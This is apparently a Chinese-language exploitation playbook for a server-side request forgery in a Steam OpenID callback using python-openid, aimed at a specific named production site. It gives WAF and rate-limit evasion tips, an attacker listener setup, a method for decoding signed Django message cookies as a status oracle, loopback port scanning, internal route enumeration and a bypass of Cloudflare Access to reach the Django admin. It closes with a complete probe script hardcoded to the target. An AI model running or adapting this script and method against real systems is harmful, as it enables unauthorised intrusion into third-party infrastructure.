# OpenID 2.0 回调 claimed_id SSRF / Yadis 发现型 SSRF

**适用面**：任何用 python-openid / django-social-auth 做 Steam（或其它 OpenID 2.0）登录、且把 `openid.claimed_id` 直接丢给 Yadis 发现的端点。
首发实测目标：`POST /api/auth/social/complete/steam/`（Django + social-auth + python-openid 3.2.0），零凭据。

**为什么是 SSRF 而不是普通登录报错**：`openid.claimed_id` 完全由请求方控制，服务端对它就地发起 HTTP GET 做 Yadis 发现；没有 `steamcommunity.com` 域名白名单，也没有内网地址过滤。失败原因（目标返回的 status / 连不上 / 目标不是合法 OpenID）被塞进 Django messages 签名 cookie 再 302 回 `/auth/login?error=oauth`——于是 cookie 变成可盲读的状态码 oracle。

---

## 0. 前置条件

- 目标端点对外匿名可达，不需要账号 / Cookie / CSRF token。
- 必须带**桌面** Chrome UA（`Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/131.0.0.0 ...`），移动 UA 或不带 UA 可能被 WAF 挡。
- 本机若配了环境代理，curl 一律 `--noproxy '*'`（否则出口不对、Set-Cookie 可能落到代理的错误页上）。
- 一个能收 POST 的公网主机（可选），只用于证明"出站确实是目标源站发的"。
- 限速纪律：每批 ≤50 条、间隔 2.2s、批间冷却 ≥60s。

---

## 1. 基线与"出站是源站发的"

自建监听：

```bash
python3 -m http.server 18889 --bind 0.0.0.0     # 或自写 JSONL 记录器
```

把 `openid.claimed_id=http://<你的公网IP>:18889/openid/id/76561198000000001` 发过去。监听侧应看到：

```json
{"ip":"135.181.57.214","method":"GET","path":"/openid/id/76561198000000001",
 "ua":"python-openid/3.2.0 (linux) Python-urllib/3.11"}
{"ip":"135.181.57.214","method":"POST","path":"/openid/login",
 "body":"openid.mode=check_authentication&openid.op_endpoint=http%3A%2F%2F<你的IP>%3A18889%2Fopenid%2Flogin&..."}
```

这一条同时证明三件事：**发现地址、`op_endpoint`（认证信任锚）、`check_authentication` 落地主机全部由请求方控制**。
（顺带说明：如果目标是真 Steam 登录，`check_authentication` 本该打到 steamcommunity.com，现在打到你手上——这也是伪造断言的入口，但那是另一类漏洞，别混淆。）

---

## 2. 无域名白名单

```
claimed_id=http://example.com/       → 313ms  "Authentication failed: No OpenID information found at http://example.com/"
claimed_id=https://www.google.com/   → 303ms  "No OpenID information found at https://www.google.com/"
```

任意外部 URL 都会被出站抓取 ⇒ 任意 URL SSRF，可继续往内网打。

---

## 3. 回环端口盲探

`claimed_id=http://127.0.0.1:<port>/oid`：

| 目标 | 回显 | 判读 |
|---|---|---|
| `127.0.0.1:8000` | `HTTP Response status from identity URL host is not 200. Got status 404` | 端口开且有 HTTP（404 是路径不存在）|
| `127.0.0.1:1 / 80 / 443 / 22 / 25 / 53 / 3000 / 5000 / 5432 / 5601 / 6379 / 8080 / 8081 / 8443 / 8888 / 9000 / 9090 / 9200 / 27017` | `The authentication provider could not be reached` | 连不上 |
| `file:///etc/passwd` | 立即 `could not be reached` | file scheme 不可用（urllib 只走 http/https）|

---

## 4. 三态判读 + Django messages cookie 离线解码

响应是 `302 Location: /auth/login?error=oauth` + `Set-Cookie: messages=.eJ...:1a2b3c:<sig>`。
Django `signing.dumps(compress=True)` 的格式是 `[.<base64url(zlib(json))>]:<ts>:<sig>`，**只要解签名段之前的部分，不需要 SECRET_KEY**：

```
payload = cookie.split(':',1)[0]
if payload.startswith('.'): payload = payload[1:]; json = zlib.decompress(b64url_decode(payload))
```

解出来形如：

```json
[["__json_message",0,40,"Authentication failed: No OpenID information found at http://127.0.0.1:8000/api/health/","social-auth steam"]]
```

**三态判据**：

| 回显片段 | 含义 |
|---|---|
| `Got status <N>` | 内网该路径返回 HTTP `<N>` |
| `No OpenID information found at <url>` | 内网最终 **200**（注意 302 会被 follow，200 可能只是登录页）|
| `The authentication provider could not be reached` | 连不上（端口关 / 不可路由 / scheme 不支持）|
| 拿不到 `messages` cookie | **先判限速**，不是"路径不存在" |

---

## 5. 把 SSRF 当内网浏览原语：65 条路径的实测结果

固定 `openid.claimed_id = openid.identity = http://127.0.0.1:8000<path>`：

```
200 → /api/health/  /api/products/  /api/products/catalog/geo/  /api/payments/fx/
      /django/admin/  /django/admin/login/  /django/admin/jsi18n/  /static/admin/css/base.css
401 → /api/orders/  /api/orders/orders/  /api/orders/create-wallet-order/  /api/auth/profile/
      /api/wallet/balance/  /api/loyalty/check-in/  /api/chat/openclaw/
405 → /api/orders/create-stripe-order/  /api/orders/confirm-stripe/  /api/payments/webhook/stripe/
      /api/vouchers/validate/  /api/auth/token/
404 → / /health /healthz /metrics /docs /openapi.json /swagger /redoc /api/ /api/schema/
      /api/admin/ /api/v1/ /admin-console/ /admin/ /django/ /static/ /media/ /ingest/
      /ingest/api/ /_next/ /.git/config /.env /backup.zip /db.sqlite3 /settings.py ...
```

结论：
- `127.0.0.1:8000` **就是源站本机 Django**（路由集与公网 Django 完全一致，非 envoy、非独立服务）。
- `/api/schema/`、`/api/admin/`、`/api/v1/`、`/admin-console/`、`/ingest/` 在源站 urlconf 里**根本不存在**——公网上它们返回 302 只是 Cloudflare Access 对整段前缀的策略，别误判成隐藏后台。
- 405 说明 POST 类端点（下单/支付/兑换）在源站真实存在，且方法允许集可盲测。

---

## 6. 关键影响：绕过 Cloudflare Access

同一时刻对照：

```bash
# 公网（边缘）
curl -sk --noproxy '*' -A "$UA" https://gameplug.net/django/admin/
#   302 Location: https://<team>.cloudflareaccess.com/cdn-cgi/access/login/gameplug.net?...redirect_url=%2Fdjango%2Fadmin%2F

# 经 SSRF 从回环
claimed_id=http://127.0.0.1:8000/django/admin/        → "No OpenID information found at ..." = 200
claimed_id=http://127.0.0.1:8000/django/admin/login/  → 200
claimed_id=http://127.0.0.1:8000/django/admin/jsi18n/ → 200
```

⇒ **Cloudflare Access 只在边缘生效，源站不做该拦截**；从回环发起的请求可完整跳过它，触达真实 Django admin 登录面。这是同类"CF Access 保护下的源站"里最值钱的一环：边缘 302 ≠ 源站 302，SSRF 出站等于拿到一张免 CF 的内部访问票。

（注意：`/django/admin/` 的 200 是 302→follow→登录页 200 的结果，**不代表匿名可读后台数据**。）

---

## 7. 能力边界（如实证否，别过度声称）

- **读不到响应正文**。`python-openid/yadis/discover.py` 只有在响应是合法 XRDS、或带 `X-XRDS-Location` 头 / `<meta http-equiv="X-XRDS-Location">` 时，才把内容带进错误文案。Django 的 HTML/JSON 两者皆无 ⇒ 这是**纯状态码 oracle**：能枚举路由存在性 + 方法允许集 + 端口存活，不能取内容。
- 对需要 body 才能判断的漏洞（如返回体里的 key、报错堆栈）这条打不出，别硬报。

---

## 8. 失败时的常见原因

| 现象 | 原因 | 处置 |
|---|---|---|
| 拿不到 `messages` cookie，且 HTTP 503 + `retry-after: 30` + `server: cloudflare` | **被限速** | 冷却 60s+，缩小批量、加大间隔；不要把 503 判成"路径不存在" |
| 所有 URL 都 `could not be reached`，连 `example.com` 也不行 | 出站被整体封禁 / 端点没走 Yadis 分支 | 先发一个已知能通的公网 URL 做阳性对照 |
| 每个请求都 302 到 `/auth/login?error=oauth` 但 cookie 解不出 | UA 不是桌面版 / 走了本机代理 | 换桌面 Chrome UA，`--noproxy '*'` |
| 回显里是 `"Authentication failed: ..."` 但没有 `Got status` | 目标不是 Django 站点，或该版本 python-openid 文案不同 | 先 dump 原始 cookie 前 200 字节看结构 |
| 公网 `curl` 直达返回 302 CF Access，误判成"后台可访问" | 边缘策略 vs 源站真实响应混淆 | 必须走回环那一发才算数 |

---

## 9. 参考脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""OpenID 2.0 回调 claimed_id SSRF / Yadis 发现型 SSRF 探针
用法:
  python3 openid_claimedid_ssrf_probe.py http://example.com/
  python3 openid_claimedid_ssrf_probe.py --portscan
  python3 openid_claimedid_ssrf_probe.py -f paths.txt --base http://127.0.0.1:8000
"""
import argparse, base64, json, re, ssl, sys, time
import http.client
from urllib.parse import quote

HOST    = "gameplug.net"
EP_PATH = "/api/auth/social/complete/steam/"
RETURN  = "https://" + HOST + EP_PATH
UA      = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
           "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

PORTS = [8000, 80, 443, 22, 25, 53, 3000, 5000, 5432, 5601, 6379,
         8080, 8081, 8443, 8888, 9000, 9090, 9200, 27017]


def body_of(claimed_id):
    kv = [
        ("openid.ns", "http://specs.openid.net/auth/2.0"),
        ("openid.mode", "id_res"),
        ("openid.op_endpoint", "https://steamcommunity.com/openid/login"),
        ("openid.claimed_id", claimed_id),
        ("openid.identity", claimed_id),
        ("openid.return_to", RETURN),
        ("openid.response_nonce", "2026-11-09T19:00:00Zq1"),
        ("openid.assoc_handle", "1234567890"),
        ("openid.signed",
         "op_endpoint,claimed_id,identity,return_to,response_nonce,assoc_handle"),
        ("openid.sig", "AAAA"),
    ]
    return "&".join(k + "=" + quote(v, safe="") for k, v in kv)


def b64d(s):
    s += "=" * (-len(s) % 4)
    try:
        return base64.urlsafe_b64decode(s)
    except Exception:
        return base64.b64decode(s)


def decode_messages(cookie_value):
    """Django 签名 cookie: [<.b64url(zlib(json))>]:<ts>:<sig> —— 只解前段，不验签"""
    payload = cookie_value.split(":", 1)[0]
    compressed = payload.startswith(".")
    if compressed:
        payload = payload[1:]
    raw = b64d(payload)
    if compressed:
        try:
            raw = __import__("zlib").decompress(raw)
        except Exception:
            pass
    try:
        return json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        return None


def send(claimed_id, timeout=40):
    conn = http.client.HTTPSConnection(HOST, 443, timeout=timeout,
                                       context=ssl.create_default_context())
    try:
        conn.request("POST", EP_PATH, body_of(claimed_id), {
            "Host": HOST,
            "User-Agent": UA,
            "Content-Type": "application/x-www-form-urlencoded",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        })
        r = conn.getresponse()
        r.read()
        status = r.status
        cookies = r.msg.get_all("Set-Cookie") or []
    finally:
        conn.close()
    for c in cookies:
        m = re.match(r"\s*messages=([^;]+)", c)
        if m:
            return status, decode_messages(m.group(1))
    return status, None


def classify(status, msgs):
    if msgs is None:
        return "NO-COOKIE", "（无 messages cookie：先怀疑限速/被拦，勿判成路径不存在）"
    txt = json.dumps(msgs, ensure_ascii=False)
    m = re.search(r"Got status (\d{3})", txt)
    if m:
        return "HTTP " + m.group(1), txt
    if "No OpenID information found at" in txt:
        return "HTTP 200", txt
    if "could not be reached" in txt:
        return "UNREACHABLE", txt
    return "OTHER", txt


def probe(url, pause):
    st, msgs = send(url)
    verdict, txt = classify(st, msgs)
    print("[%s] %-12s %s" % (st, verdict, url), flush=True)
    print("       %s" % txt[:320], flush=True)
    time.sleep(pause)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("url", nargs="?")
    ap.add_argument("-f", "--file")
    ap.add_argument("--base", default="http://127.0.0.1:8000")
    ap.add_argument("--portscan", action="store_true")
    ap.add_argument("--pause", type=float, default=2.2)
    a = ap.parse_args()

    if a.portscan:
        for p in PORTS:
            probe("http://127.0.0.1:%d/oid" % p, a.pause)
    elif a.file:
        for line in open(a.file):
            p = line.strip()
            if not p or p.startswith("#"):
                continue
            probe(a.base.rstrip("/") + "/" + p.lstrip("/"), a.pause)
    elif a.url:
        probe(a.url, a.pause)
    else:
        ap.print_help()

if __name__ == "__main__":
    main()
```

---

## 10. 与相关条目的区别（避免误套）

- 本条是 **claimed_id 出站抓取 SSRF**（读不到正文，纯状态 oracle）。
- 同一族端点上的「Steam OpenID 断言不验签 → 伪造 SteamID 绑定」（见 kgen 系条目）是**另一个 bug**：那边利用的是 `check_authentication` 信任锚可被请求方控制 ⇒ 任意伪造断言即登录。两者常同时存在，发现一个后顺手测另一个。
- 同目标 gameplug 的「Cloudflare Access 前缀策略覆盖不全（/static/、/media/ 裸露）」是**边缘策略**问题，本条是**源站 SSRF**问题，可互相印证但不可互相替代。